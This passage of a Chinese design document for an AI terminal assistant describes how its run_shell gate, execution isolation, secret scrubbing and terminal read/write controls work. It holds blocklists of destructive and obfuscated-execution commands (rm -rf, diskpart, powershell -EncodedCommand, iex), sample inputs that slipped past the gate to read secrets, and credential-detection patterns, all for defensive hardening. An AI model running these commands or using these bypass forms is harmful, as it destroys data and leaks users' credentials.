  `-SimpleMatch` 等无值开关与引号内逗号文件名让位于数组语义,
  fail-closed。
  **同日 round-3 收口(表达式路径与 stop-parsing)**:① 表达式路径
  逃逸 —— `extract_paths_for_base_for` 出口统一守卫:Windows flavor
  下提取出的路径 token 仍以 `(` / `@` / `$` 开头即换
  `//<expr-path:…>` 必拒标记(`(expr)` 分组、`@(...)` 数组子表达式
  在 gate 另有 Layer 0a 拦,本守卫覆盖不经 Layer 0a 的调用路径;
  非 USERPROFILE 的 `$env:VAR` 运行时展开是本守卫独立堵住的层);
  可展开 home 变量(`$HOME` / `${HOME}` / `$env:USERPROFILE`,带
  分隔边界)例外,root 内 `(` 开头怪文件名被拒是刻意的 fail-closed
  取舍。② PowerShell stop-parsing token `--%`(之后 %VAR% 按 cmd
  语义无条件展开,静态分析失效)段级 fail-closed —— 挂在所有层
  之前,trusted root 内路径带 `--%` 同拒。③ `Get-FileHash` 继承
  md5/shasum 同级内容 hash oracle 闸(M-sec-3;`-Algorithm` 值不
  误拒,`-Path=` 内联形态补提取)。④ `mount` 从 Windows METADATA
  剔除 —— pwsh 内建别名 `mount` → `New-PSDrive`(建驱动器映射,
  含 UNC/WebDAV,SMB 出站 NTLM 中继面),与 `type` / `find` 例外
  同型;macOS / Linux 的 `mount` 保留不动。**别名原则**:pwsh 内建
  别名一律按目标 cmdlet 的真实语义归类(cat/type → Get-Content 读
  文件、mount → New-PSDrive 建映射),不按名字继承 Unix 同名词的
  归类。TS 镜像同批同步。
  **同日 round-4 收口(PSDrive 限定符 + 冒号内联旗标)**:⑤ PSDrive
  限定符路径逃逸 —— `env:PATH` / `HKLM:\…` / `Variable:HOME` 等多
  字符限定符不是盘符(绝对路径判定只认单字母盘符),旧实现落相对
  路径拼 cwd(cwd==trusted root 时过闸),pwsh 运行时按 PSDrive
  内容读取(环境变量里的 API key 直达 LLM 上下文,实证);
  `resolve_cleaned_for` 在 cwd 拼接前检查首段限定符
  (`[A-Za-z][A-Za-z0-9]*:` 且冒号前长度 >1 → fail-closed),一处
  收口覆盖 METADATA / FILE_READERS / TRUSTED_READ / 下载 / 重定向
  全部层;无误杀论证:`:` 在 Win32 文件名非法、盘符单字母、ADS
  必带文件前缀(无 `.` 的 `name:stream` 被拒是刻意的 fail-closed
  取舍)、URL 形态在路径上下文无意义;Unix flavor 完全不动(冒号
  是 Unix 合法文件名字符)。⑥ PowerShell 冒号内联旗标
  `-Flag:value` 与空格 / `=` 同义 —— 通用提取臂此前只剥 `=` 内联,
  `Get-FileHash -Path:C:\…` / `ls -Path:C:\…\.ssh` 整 token 被当
  普通旗标跳过,内容 oracle 闸与 V7 凭证目录闸同被绕(实证);
  现 `flag_match_name` 对限定 pwsh cmdlet base(get-content / gc /
  type / format-hex / get-filehash / get-childitem / ls / dir / gci)
  在 Windows flavor 下同认 `:` 内联(只认已知吃值/路径旗标,未知
  旗标维持跳过),与 select-string 提取器三形态口径对齐;Unix 命令
  无冒号旗标语义,不受影响。TS 镜像同批同步。
  PowerShell 命令名大小写不敏感:Windows 表
  条目小写存储,查表前 base 归一小写(`table_base_key`)。
  2026-08-24 收尾:METADATA 追加 `Get-Command`(= which 的 pwsh
  语义正解 —— `where` 在 pwsh 里是 `Where-Object` alias,运行时会
  错;`where.exe` 显式形态仍在表内);`table_base_key` 的 Windows
  归一追加**剥结尾 `.exe`**(大小写不敏感,`where.exe` /
  `Get-Content.exe` 与裸名同义命中;**Unix 不剥**,`.exe` 在 Unix
  是合法文件名字符)。剥后缀的 key 只用于查 allowlist/三表,不改变
  实际执行的命令,allowlist 条目全是只读语义,无提权面(评估详见
  policy.rs `table_base_key` 注释)。
- **黑名单 / safety 危险面**:两平台收同一份**全局并集**(不按
  flavor 分)。policy 永久黑名单追加 `iex` / `Invoke-Expression`、
  嵌套 `powershell` / `pwsh`(整条命令名,覆盖 `-enc` /
  `-EncodedCommand` base64 隐匿执行的一切形态)、`cmd /c|/k`、`wsl`、
  `Get|Set-Clipboard`(对齐 `pbpaste`/`pbcopy`)。safety DANGEROUS
  追加 `format <盘符>:`(锚定盘符,避免误杀 `git format-patch`)、
  `diskpart` / `bcdedit` / `reg add|delete` / `Set-ExecutionPolicy` /
  `Stop|Restart-Computer` / `Clear-Disk` / `Remove-Item -Recurse
  -Force`(对齐 `rm -rf`);OPERATION 追加 `Stop|Restart-Process`、
  `Stop|Start|Restart-Service`、`Set|Add-Content` / `Out-File`、
  `New|Rename|Move|Copy-Item`。
- **trusted root 路径归一化**(安全不变量,fail-closed):
  `%USERPROFILE%` 与 `$env:USERPROFILE` 展开(大小写不敏感,其余
  形态不展开即拒);`\` / `/` 统一归一为 `/`;盘符与整个路径比较
  大小写不敏感(NTFS 语义,Unix 保持敏感);UNC(`\\server\share`)
  一律 deny;`..` 逃逸沿用归一化后前缀检查;`.kaya-evil` 类前缀
  误判沿用「精确相等 或 root + `/`」边界检查;**8.3 短名**
  (`KAYA~1`)无法纯字符串判定 —— 以「归一后任何路径段含 `~`
  即拒」收紧兜底(Windows-only 规则,macOS 行为不变)。空设备
  例外按 flavor:Unix `/dev/null`(输入侧加 `/dev/zero` /
  `/dev/urandom`),Windows `NUL` / `$null` —— Windows 形态不并
  进 Unix(`NUL` 在 Unix 是普通文件名,放行会让 `echo x > NUL`
  在 cwd 写盘)。归一化全部做成 flavor 参数纯函数,Windows 用例
  在 macOS host 上全量可测。
- **heredoc / `$(...)` 扫描评估结论**:PowerShell 无 heredoc 语法,
  既有扫描对 PowerShell 命令串**无误报**;`$(` 在 PowerShell 是子
  表达式(执行通道),Layer 0a 继续硬拒;**反引号在 PowerShell 是
  转义符**不是命令替换 —— Windows flavor 不再把反引号当命令替换
  拦截(否则 `Write-Output "a`nb"` 误杀)。漏报面(PowerShell
  here-string `@"..."@`)不强行补,由 allowlist-miss catch-all 兜底。
- **PowerShell 执行形态一律硬拒**(2026-08-24 review,fail-closed):
  Windows flavor 下 Layer 0a 把未加引号的 `(` 与 `$(` 同级硬拒 —
  — `(...)` 分组子表达式与 `@(...)` 数组子表达式都是**先求值再当
  参数**的合法 PowerShell 语法(`Write-Output (Get-Content file)`
  此前绕过整个 gate)。双引号内裸 `(` 是字面量不拦(PowerShell
  双引号只插值 `$(` 与反引号);误杀 `(Get-Date).Year` 类合法形态
  是刻意取舍,内部命令拆成独立调用即可。同批:**`\` 在 PowerShell
  是路径分隔符不是转义符**,命令替换扫描器与重定向扫描器
  (strip_unquoted_redirects)的两字符反斜杠跳过在 Windows flavor
  全部禁用 —— 否则 `C:\$(Get-Clipboard)` 的 `$(`、`Get-Date \>
  out.txt` 的 `\>` 被当转义对吃掉,分别造成任意读 / 任意写
  fail-open。Round 2 起分段器(split_segments)同样禁用跳过:
  `;` / `|` 在 PowerShell 不要求前后空白,`Write-Output x\;Get-
  Content C:\secret` 的 `\;` / `\|` 转义形态曾把整条命令吞成单段
  (base ∈ METADATA 放行,被吞的 reader 永远扫不到),现同样硬拒。
  Unix 行为逐字节不变(zsh 的 `\` 转义语义与裸 `(...)`
  语法错误性质不变)。
- **gate 显式 flavor 化**(2026-08-24 review):`check_run_shell_policy`
  拆出 `check_run_shell_policy_for(command, ctx, flavor)` 薄壳,
  gate 全程(三表 / 查表 key / basename / 命令替换与重定向扫描 /
  trusted read+download / trusted-root 归一)按 flavor 透传,不再
  内部硬编码 `OsFlavor::current()` —— Windows 分支的端到端回归
  测试在 macOS host 上直接可跑,与 TS 镜像矩阵对齐。
- **cmdlet 旗标形态**:路径提取识别 PowerShell 的三种旗标赋值形态
  —— `-Path value`(空格)、`-Path:value`(冒号内联)、`-Path=value`
  (等号内联,2026-08-24 补;此前 `Select-String -Path=C:\secret`
  的 `=` 形态不识别导致路径集为空、被误判 stdin-only 放行,是
  fail-open,已修复并加回归矩阵)。`Get-Content` / `type` /
  `Format-Hex` 的 `-Path=` / `-LiteralPath=` 值同样当路径过
  trusted_root 校验;`-Tail=5` 类「值不是路径」的旗标不误判。
  **旗标前缀缩写**(`-pa` = `-Path`)不识别 —— 按未知旗标跳过,
  由无路径判定(Layer 6 拒)/ allowlist-miss 兜底,属已知残余风险。
- **scrub safe-name**:env-var scrub 的关键词正则(`KEY` / `SECRET`
  / `TOKEN` / `PASSWORD` / …)自 Round-58 起没有 safe-name 白名单
  (旧 deny-list 是死代码已删);Windows 系统变量(`USERPROFILE` /
  `APPDATA` / `PSMODULEPATH` 等)均不含上述关键词,天然不会被
  redact,**无需新增任何条目**。

---

## 6. 第三关:Execute 隔离

源码: `crates/kaya-core/src/llm/tools/run_shell.rs`(stage 3)

AI 调 `run_shell` 时,Rust **独立** spawn 一个 `zsh -f -c <cmd>` 子进程:

- `-f` 抑制 `~/.zshrc` 加载 — 这是**关键**。如果不抑制,用户在 rc 文件
  里定义的 alias `ls='rm -rf $HOME/.cache'` 会被展开,policy 检查的是
  字面命令名(`ls`),但实际执行的是 `rm -rf`。
- **不走用户的 PTY**。完全独立的子进程,失败不影响 xterm 状态。
- **默认 8 秒超时**(`DEFAULT_TIMEOUT_SECS`;用户可经 `run_shell.timeout_secs`
  配置;`du` / `find` / `grep` 等慢扫描命令下限 30s,`SLOW_SCAN_MIN_SECS`)
  + **100KB 输出上限**。超时直接 kill。
- **无网络状态保留**:不像用户在 shell 里累计的 venv / conda / alias,
  AI 的子进程每次都是干净的 zsh — 副作用不污染用户环境。
- **子进程环境 = boot 捕获 + Strict scrubbed 快照,不是裸继承**(round-70):
  app 启动时经 `zsh -l -c 'printenv -0'`(Windows:进程 env)捕获一份
  环境,**逐值过最激进档 scrub**(API key / PEM / 云凭据变成
  `[REDACTED:…]`)后按 KEY=VALUE 逐键注入子进程;快照里没有的键才从
  kaya 父进程继承。这样从 Finder/launchd 启动(最小 env)子进程也能看到
  brew/nvm PATH,而用户 env 里的 secret 不会原样进子进程。IM channel 自
  2026-09-07 起与桌面 chat 共享**同一份**快照(此前 IM 侧为空快照,
  只继承父进程 env,见 §4.6)。

> Windows 移植 Phase 1d(2026-08-24):Windows 上子进程是
> `pwsh/powershell -NoProfile -Command <cmd>`(参数形态由
> `pty::env::shell_exec_args` 按 shell 文件名分派)——`-NoProfile`
> 不加载 `$PROFILE`,与 `-f` 同设计意图;超时杀进程走
> `taskkill /PID <pid> /T /F` 进程树(unix 是 killpg 进程组);
> boot 环境捕获(`capture_user_env`)整体跳过,直接用进程 env
> (Windows GUI 启动无 launchd env 缺失问题)。五道关卡结构不变。
> W1.3(2026-08-25)起 Windows 下 `-Command` 前注入
> `[Console]::OutputEncoding=UTF8` prelude(gate 之后注入,不影响
> policy/safety 语义),管道字节解码加 GBK 兜底(中文系统 native exe
> 本地化输出)。

---

## 7. 第四关:Output Scrub(凭据脱敏)

源码: `crates/kaya-core/src/llm/scrub.rs` + TS mirror
`src/lib/scrubber.ts`

### 7.1 Round-54 (2026-06-25) 三层 Tier 设计

把 ~38 类 secret / PII 模式按"是不是必须不能漏"分成三层(v2.1.10
review R2 对照 gitleaks 常见规则补了 8 类,见 Tier 0 列表末尾):

**Tier 0 — Core(所有档都跑,Minimal / Balanced / Strict 都启用)**

核心 secret,绝不能被档位门控 —— 用户选"strict"(UI 最弱)也
不能漏掉 API key / PEM 私钥。~36 类(v3.0.7 起含 gitleaks 对齐补的
8 条,见 §7.8):

- Provider tokens: AWS(`AKIA[16 chars]` + `AWS_ACCESS_KEY_ID=` /
  `AWS_SECRET_ACCESS_KEY=` 前缀两种形式) / GitHub PAT(4 个子类:
  `ghp_` / `gho_` / `github_pat_` / `(ghu|ghs|ghr)_`) / GitLab PAT
  / Anthropic / OpenAI (`sk-proj-`) / DeepSeek / Moonshot
  (`sk-[32+ chars]`) / Stripe (`sk_live_` / `sk_test_`) / Slack /
  Telegram bot / Tavily (`tvly-[A-Za-z0-9_-]{20,}`) /
  **v2.1.10 review R2 补齐(gitleaks 对齐)**:Slack app-level
  (`xapp-<数字>-…`) / npm (`npm_`+恰好 36 位) / PyPI
  (`pypi-AgEIcHlwaS5vcmc` 固定前缀+50+ 字符) / SendGrid
  (`SG.`+恰好 22+43 两段) / DigitalOcean (`dop_v1_`+恰好 64 位
  小写 hex) / Shopify (`shpat_`+恰好 32 位 hex) / Twilio
  (`SK`+恰好 32 位小写 hex) / 三段式 JWT
  (`eyJ…​.…​.…`,每段 ≥8 字符,类别 `jwt`)
- 通用 `api_key=xxx` 形式 (有 fake-key 过滤: `xxx` / `changeme` /
  `placeholder` 等不误吃)。**2026-08-20 review C3**:值前加可选引号
  `['"]?` —— 旧 `~/.kaya/agent-providers.json` 存 `"api_key": "sk-…"`
  (JSON 形式;该文件 2026-09-10 起由统一模型库取代,key 本身已上收
  keychain,但 `.json.migrated` 残留与各 agent 自己的配置文件仍可能含
  JSON 形式的 key),旧的 `:` 形式正则被 `:` 与值之间的 `"` 阻断,整条 JSON
  值会经 trusted-read `cat` 漏给 LLM。Rust `API_KEY_RE` 与 TS
  `scrubber.ts` 对齐(TS 原本就有 `['"]?`),parity 测试
  `scrubs_api_key_json_quoted_value` 锁两侧。
- Bearer token: 合并了 `Authorization: Bearer eyJ...` 和裸
  `eyJ...eyJ...` 两种形式,统一类别名 `bearer-token`。**v2.1.10
  review R2**:Rust 侧补齐裸 `eyJ…eyJ…` 备选分支(此前 Rust 无此
  形态,裸 JWT 只靠 entropy 兜底拦头段,`.` 切开的 payload /
  signature 段会漏);payload 非 `eyJ` 开头的三段式 JWT 由新增的
  `jwt` 类别兜底(两侧一致)
- URL credentials (http(s)://user:pass@)
- PEM 私钥整块 (BEGIN + body + END,7 种 type 变体)
- DB URL password (`mysql://` / `postgres://` / `mongodb://` /
  `redis://` / `amqp://` / `rabbitmq://` / `sftp://` / `smtp://` 携带
  user:pass@)
- High-entropy fallback (`\b[A-Za-z0-9+=]{20,}\b` + 类多样性 +
  至少 2 个不同字符 + 不是 PEM block + 不是自然语言)

**Tier 1 — Env(balanced + aggressive 跑)**

- `KEY=value` / `export FOO=bar` 模式 (有 `PATH` / `HOME` 等安全
  key 的 deny list,只 redact 真敏感的)
- 云厂商 key: GCP (`AIza[35 chars]`) / Azure (`AccountKey=` + 86-88
  base64) / Alibaba (`LTAI[16+ chars]`)

**Tier 2 — PII(aggressive 档独有)**

- email
- phone (CN `1[3-9]\d{9}` + intl `\+[1-9]\d{6,14}`)
- US SSN (`\d{3}-\d{2}-\d{4}`)
- credit card (过 Luhn 校验才视为真卡,16 位硬件 UUID 不会被误吃)
- id-cn 中国身份证号(17–19 位数字串 + 18 位 X/x 校验位形,整 span 脱敏;round-58 去掉校验和门、round-72 放宽到 17–19 位、2026-07-20 review 修复 Rust 侧 19 位泄漏 + X 校验位同 span)。**注册表顺序:id-cn 在 credit-card 之前**——同串同时过 GB-11643 校验位与 Luhn 时类别判 id-cn,Rust(`tier2_pii`)与 TS(`scrubber.ts` registry)顺序必须一致(两侧各有交集 fixture 锁 `1101052000010100008`;drift → audit-judge category-mismatch)

### 7.2 三档严格度 — 命名是反的(故意的)

| 前端标签 | Rust 端 | 触发范围 |
|---|---|---|
| `aggressive` (默认) | `Strict` | Tier 0 + 1 + 2 |
| `balanced` | `Balanced` | Tier 0 + 1 |
| `strict` | `Minimal` | Tier 0(不再仅跑 high-entropy) |

**high-entropy 永远最后跑(所有档)**:2026-07-20 review 修复前 Rust 把
`scrub_high_entropy` 放在 tier0 **开头**附近(先于具体 pattern),与 TS
镜像(registry 最后一项)优先级相反 → 含 ID 的 20+ 字符长串两侧类别分裂
(Rust `entropy-string` / TS `id-cn`,audit-judge category drift)。现在
Rust 在所有档的 tier 派发**之后**跑 entropy——具体 pattern (id-cn /
provider key 等) 先赢类别,entropy 兜底,两侧逐形状对齐(回归锁:
`crates/kaya-core/tests/id_cn_entropy_mirror.rs` ↔
`scrubber.test.ts` "round-2 mirror parity")。

**Round-54 行为变更(隐私优先)**:

- **默认值改为 `aggressive`**:pre-round-54 的 `Balanced` 默认会让
  PII 漏,违背 privacy-first 定位。CLI / 桌面端 / 未知字符串兜底
  全部跟 `aggressive`。
- **核心 secret 模式在所有档都跑**:pre-round-54 时,`aws-access-key` /
  `private-key` / `bearer-token` / `github-pat-*` / `slack-token`
  在 Rust 端的 `Balanced` 档才启用,`Minimal`(用户"strict")档会
  漏这些 —— TS 端则在 `strict` 档就跑,两端行为不一致。round-54
  把所有核心 secret 提到 Tier 0,统一两边行为。
- **store v18 硬迁移**:桌面端 `localStorage.scrubLevel == "balanced"`
  / `"strict"` 的存量用户被自动升级到 `"aggressive"`(`store.ts`
  v17→v18 迁移 body)。CLI config.toml 显式写过的 `scrub_level` 不
  被覆盖 —— CLI 尊重显式配置,只改默认值。

`scrub.rs::frontend_name_to_scrub_level` 是单一真相源。命名是
**反**的,因为 Rust 端以"严格 = 拦更多"为基准,前端 UI 标签
"aggressive = 拦更多"是用户视角。两边命名合理,反着翻译才一致。
**修改这一对映射时,README / CLAUDE.md / scrub.rs 头注释三处都要改**。

### 7.3 Round-55 (2026-06-26) 跟进 — TS/Rust regex 形态对齐补丁

Round-54 落地后,code review 发现 9 处 TS / Rust pattern 形态不齐。
这一节列出对 §7.1 Tier 设计有强化的补丁。完整 spec + 测试见
[`docs/superpowers/specs/2026-06-25-scrub-default-aggressive-design.md` §11](./superpowers/specs/2026-06-25-scrub-default-aggressive-design.md)。

**对 §7.1 Tier 0 的强化**(都是 Tier 0 直接关系到安全的):

- **`env-var-secret` (Tier 1) 多行匹配**:之前 regex 没有 `m` flag,`^`
  只匹配 input 起头,`printenv` / `env` dump 第 2 行起的 secret
  全部绕过。round-55 加 `m` flag(TS) / `(?m)` (Rust),每一行
  都过扫描 + deny list。`API_KEY=sk_live_xxx\nSECRET_KEY=yyy`
  这种 dump 现在正确 redact。
- **`aws-access-key` 加 `AWS_SECRET_ACCESS_KEY=` 前缀支持**:之前 TS
  regex 只匹配裸 `AKIA[16 chars]` 或 `AWS_ACCESS_KEY_ID=AKIA...`,
  真正的 40-char `AWS_SECRET_ACCESS_KEY=<base64>`(没 AKIA 前缀)
  漏。Rust 端从 round-7 起就有。round-55 TS 端加上。
- **`deepseek-key` 加 `\b` 边界 + `_`/`-` 字符**:之前 TS regex
  `/sk-[A-Za-z0-9]{32,}/` 没有 word boundary,内部带 `-` 的 token
  会漏。Rust 端从 round-7 起就有。round-55 TS 端加上。
- **`password-in-url` 支持空用户名**:`redis://:pass@host`(空
  用户名,Redis 无 ACL 模式)之前漏,现在匹配。
- **11 个 Tier 0 / Tier 1 pattern 加 `\b` 边界**(`githubPat*` /
  `gitlabPat` / `anthropicKey` / `stripeLive/Test` / `slackToken` /
  `gcpApiKey` / `alibabaAccessKey`):被标点(括号 / markdown fence /
  HTML tag)包的 token 之前被错误归类,round-55 加 `\b` 后只匹配
  真正的 token 边界,audit-judge 的 deterministic replay 不再
  报 `category-drift`。
- **`openai-key` 窄化到 `sk-proj-` 前缀**:之前 `/sk-(proj-)?.../`
  把 bare `sk-` 32+ 字符(其实是 deepseek 形状)归到 openai-key 桶,
  audit-judge replay 报 `openai-key` vs Rust `deepseek-key` 漂移。
  round-55 强制 `sk-proj-` 前缀,与 Rust `OPENAI_PROJ_KEY_RE` 对齐。
  **真正的 OpenAI legacy `sk-` key 会落到 deepseek-key 桶**(secret
  仍被 redact,只是分类标签不同 —— 这层 trade-off 在
  [`docs/superpowers/specs/2026-06-12-llm-secrets-redaction-design.md`](./superpowers/specs/2026-06-12-llm-secrets-redaction-design.md)
  Pattern 库表的 `deepseek-key` 一行说明里)。
- **`azure-storage-key` 加 `/i` flag**:小写 `accountkey=`(常见于
  `kubectl get secrets -o yaml` 输出)之前漏,现在匹配。
- **`slack-token` 字符类去掉 `o`**:之前 `[aboprs]` 含 `o`,会误匹
  配不存在的 `xoxo-...` token。Rust 端从一开始就是 `[baprs]`。

**测试强化**(11 个新增 tripwire):

- 9 个 `\b` boundary 回归测试:每个 Tier 0 pattern 各 1 个,锁定
  "被标点包时不归类到具体桶,只走 high-entropy 兜底"
- 1 个 `azure-storage-key lowercase` 回归测试
- 1 个 `slack-token xoxo-` 否定回归测试

**测试覆盖现状**(2026-08-04 重测):

- TS:2457 tests pass(71 spec files)
- Rust:测试按模块持续扩张;隐私关键模块的精确数量见 §11.1

(历史 round 的完整仓库总数容易受新增非隐私测试与已知并行 PTY flake 影响;本节只把 `npm test` 的稳定全量结果和 §11.1 可静态核对的模块数量作为当前基线。)

### 7.4 关键 invariant:整段 PEM 整块 redact

见 §4.3。Rust 用 `once_cell::Lazy<Regex>` 编译一次,7 种类型变体的
BEGIN/END 对作为 alternation。CLI / desktop / audit judge 三处共用
同一份 `ssh_key_regex()` 访问入口(2026-06-23 round-7 dedup),加新类型
时只改一处。

**Round-54 新增**:high-entropy fallback 会跳过 `-----BEGIN ... KEY-----`
整块 (public + private)。公开公钥 body 是 base64 形态(看起来像
高熵),但本就是要公开分享的;私钥 body 已经被 `private-key` 整块
redact,不需要 high-entropy 再吃一次。`PEM_BLOCK_RE`(在 Rust
和 TS 镜像都有)在 `looks_like_token` 之前先 filter 掉所有 PEM span。

### 7.5 Placeholder 格式统一

Rust + TS 两端都输出 `[REDACTED:<category>]`(2026-06-19 后统一),LLM
知道"丢了什么类型",仍能继续推理。Pre-2026-06-19 Rust 端是
`[<category>]`,前端是 `[REDACTED:<category>]`,会导致 conversation
JSON / debug JSONL / UI 显示格式不一致 — 改成统一格式修了这条。

### 7.6 外部 API 工具（round-58, 2026-06-29）

`kaya` 的 LLM 可通过 Tavily 联网搜索和抓取网页（`tavily_search` /
`tavily_extract` 工具）。所有 Tavily 返回的外部内容**默认走用户当前 `scrubLevel`
过滤**（默认 `aggressive` = Tier 0+1+2 全开），避免外部网页中潜在的 API key /
PII / 密码泄露给 LLM。

**不可信假设**：Tavily 返回的内容视为外部不可信输入，即使经过 scrub 也不能保证
100% 干净（regex 抓不到 base64 / 加密 blob）。建议 LLM 引用时人工核对关键事实。

### 7.7 terminal_read(终端输出只读可见,2026-08-09)

chat 的 `terminal_read` 工具可以列出你的终端 tab 并读取指定 tab 最近的输出
(每 tab 64 KiB ring buffer,仅内存,不落盘;采集层去 ANSI 控制序列,并做
最小行覆写模拟——`\r` 覆写当前屏幕行 / `ESC[K` 清到行尾 / `\x08` 退格 /
按终端宽度折行拼接——把 shell 重绘后的回显行还原成真实屏幕上的连续文本,
否则折行重绘会把卡号等 secret 切成碎片绕过脱敏(2026-09-17);全屏 TUI
(vim、AI CLI 等)运行期间,捕获切换为实时屏幕快照——由内置终端模拟器
(vt100)在内存中重建画面,读取的是当前屏幕文本与光标位置,同样仅内存、
不落盘,送达 AI 前与所有工具走同一 scrub 管道)。

- **何时脱敏**:终端文本只在 LLM 调用该工具时、送达 LLM 之前经 `scrub_text`
  过滤——与 run_shell / list_dir 同一管道、同一隐私档位。你在 Settings 调整
  secret redaction level 对它同样生效。
- **清单边界**:隐式清单是进程采样快照，展示当前 PTY 和前台身份经复验的本机进程项，其中纯桌面入口（`allow_local_agy = true`）对本机已核验的交互式 AGY 标为只读（`read_only`，不授予写入权限；挂接 IM 镜像或 Remote SPA 的桌面回合、非 AGY 只读汇报以及 IM / Remote SPA 入口均设 `allow_local_agy = false` 予以省略）；非交互/未核验 AGY、身份未知、正在换代的项以及跨机远端 AGY 仍省略。cwd 取识别进程的原生目录，无法读取时显示未知，不回退终端历史；清单不报告 TUI 状态。显式 `tab_id` 读取与 `agent_report` 滚动日志深读执行同源 `allow_local_agy` 隔离（`allow_local_agy = false` 时对本机 AGY 含未核验形态统一拒读并返回与未知 tab 一致的 `TargetNotFound`，不与同名远端 tab 碰撞；`native_tab_fg_agy_probe` 对无有效 `shell_pid` 的真实 PTY 及存活真实 PTY 前景探测为 `Indeterminate` 时同样 fail-closed 排除，且 `terminal_list_probe` 遇单节点 `started == 0` / 元数据缺失继续完成剩余有界祖先链或子树遍历；纯本机桌面 AGY 为只读可见，Remote SPA 读取历史审计时经 `AuditSessionsSource::read_session` 过滤本机 AGY 审计事件）。
- **cwd 不脱敏**:tab 列表展示可见 tab 的 cwd,属进程元数据(与 run_shell 的
  cwd/trusted_root 同一类别,本就不脱敏),但项目目录**名**本身可能嵌入敏感
  字符串——把秘密放进目录名的用户应当知悉。
- **固有局限**:scrub 基于模式匹配,挡不住所有秘密。在终端进行高敏操作
  (查看私钥、生产凭证等)期间,避免让 AI 读取终端,或临时把档位调到 aggressive。
- **只读边界(默认)**:默认情况下(未授权时)AI 不能向你的终端写入任何内容;
  terminal_read 没有写通道;授权后的写入见下节。

**Tab 总览与初始任务**　缩略图仅从本窗口终端的当前可见缓冲区绘制，可能包含完整命令、输出和其他敏感信息。画面只在本机内存中显示，总览不会将画面写入日志、上传或交给模型。隐藏画面会释放预览并隐藏悬停摘要，项目、标题、路径和状态仍可见。原终端已有的历史记录策略不变。

从总览创建项目终端时，会在本机检查所选目录与 Git 项目的归属。已保存的项目和 Tab 名称沿用现有的本机存储。初始任务草稿只存于内存，绑定新建窗格，清除草稿、关闭窗格或会话换代后移除。只有主动点「复制任务」或使用系统复制操作才会将正文放入系统剪贴板。清除草稿不会清空系统剪贴板。粘贴并提交后，所选编程 Agent 按它自身的配置处理正文。

**授权写入(2026-08-16,P1;2026-08-17 加总闸)**:前提是你已打开顶栏的 **coding 模式开关**——它是「驾驶」总闸门,关闭时 `terminal_write` 工具根本不注册,chat 连向终端 AI 发输入的能力都不存在;打开之后,再经你在对话中的授权卡片逐 tab 允许,chat 的 `terminal_write` 工具才可向运行白名单 AI CLI 的 tab 发送输入。授权存内存、绑定 (tab, agent 进程),进程退出或 tab 关闭即失效,app 重启清空。每次授权请求与写入记入本地审计日志(元数据:tab、agent、pid、字节数;外加经 secret 脱敏后、截取前 200 字符的输入预览,key 写入记 null)。识别前台进程在 macOS 上靠 `tcgetpgrp` + `ps` 快照,可精确判定「当前前台进程组」是否为白名单 CLI;Windows(2026-08-26 起)改为 sysinfo 进程快照 + 从该 tab shell 子进程向下做进程树子树匹配(`.exe` 后缀归一,ConPTY 无前台进程组概念,以「会话进程树内存在白名单 CLI」近似——这会把同一 shell 子树内的后台 agent 也判定为可写,是比 macOS 更宽松的安全边界),数据不出本机。R3 加固(2026-08-31):① text 参数含 ESC 等终端控制字符(除 Tab/换行外的 C0/C1)一律 `[safety:control-chars]` 拒——防授权后借 agent 回显/TUI 解析链注入终端控制序列(改窗口标题 / OSC 52 剪贴板等),控制序列只能走受枚举约束的 key 参数;② 结尾换行的提交键 `\r` 与正文隔 500ms 分两次写(paste-burst 兜底会吞连发回车),`\r` 发出前再做一次同标准的前台进程 + 授权复验——500ms 窗口内 agent 退出则 fail closed,回车不会落进普通 shell。④ 授权批准命令 `control_grant_respond` 自 2026-10-08 起要求存在对应的 pending 授权请求(无 pending 直接拒、已授权同指纹幂等放行、deny 不受门约束),WebView 内裸调 IPC 无法凭空自授。

**数字应答写入(interaction_answer,2026-08-16/17)**:terminal_write 之外的第二条「向终端写入」通道。TUI 审批菜单的数字选项随事件下发,进入共享待处理抽屉;仅点击有效选项或在聚焦该待决项时按 1-9 才调用应答。普通 Composer 的数字仍走聊天/转发路径,抽屉内输入控件和 IME 不触发数字快捷应答。Rust 侧四道复验(tab 存活锁内重读 / 前台进程白名单 driving_roster / 按最新屏幕快照重取菜单 / 选项合法)全部通过才写入。它不是 terminal_write 的旁路,不消耗 LLM 驾驶授权——选择选项是你本人的显式动作;LLM 永不代为回答。抽屉复用既有授权与应答处理器,不会另造批准路径。

**本机 Agent 续聊保护(2026-11-09)**:续聊只在你显式点击并确认后写入对应 Agent 的内置命令,不授予 LLM 新的写入通道。`shell_input_idle` 只返回布尔状态,不把进程参数、屏幕内容或凭据送入 WebView;Unix 比较 PTY 前台进程组与原 shell pid,并要求 root 属于 `sh/bash/zsh/pwsh/powershell` 白名单且没有任何后代;Windows 要求会话 shell 在进程快照中存在且没有任何后代进程,取不到权威状态时一律拒绝,标题启发式不作为安全边界。续聊确认文案明确提示未提交输入会先按 Ctrl+C 取消;续聊写入另带 `require_shell_idle` 约束进入既有用户输入 FIFO,在分票后及持有同一 pane 写域后复核,真实取消写成功后等待 500ms 再复核进程与实例,全部通过才发送恢复命令,避免未提交文本与恢复命令拼接执行。约束不持久化,普通输入的锁竞争、断连语义与独立人工 Ctrl+C 的恢复权限不变,也不新增落盘或外发。

**未知 /命令 转发(agent_command,2026-08-18)**:第三条终端写入路径。chat 输入未知 `/命令` 且当前会话已绑定 agent 时,原文转发到该 agent 的终端输入行并回车;绑定是会话级内存态(`store.agentTarget`),不写盘。后端 `run_agent_command` 镜像 interaction_answer 的 fail-closed 复验,`validate_agent_command_text` 拒绝控制字符(含 Unicode 双向/零宽字符 U+202A-202E / U+2066-2069 / U+200B-200F / U+FEFF —— Trojan Source 视觉欺骗面,R3 加固)与超限文本;转发成功记一条 user-input 审计(过 input guard)。

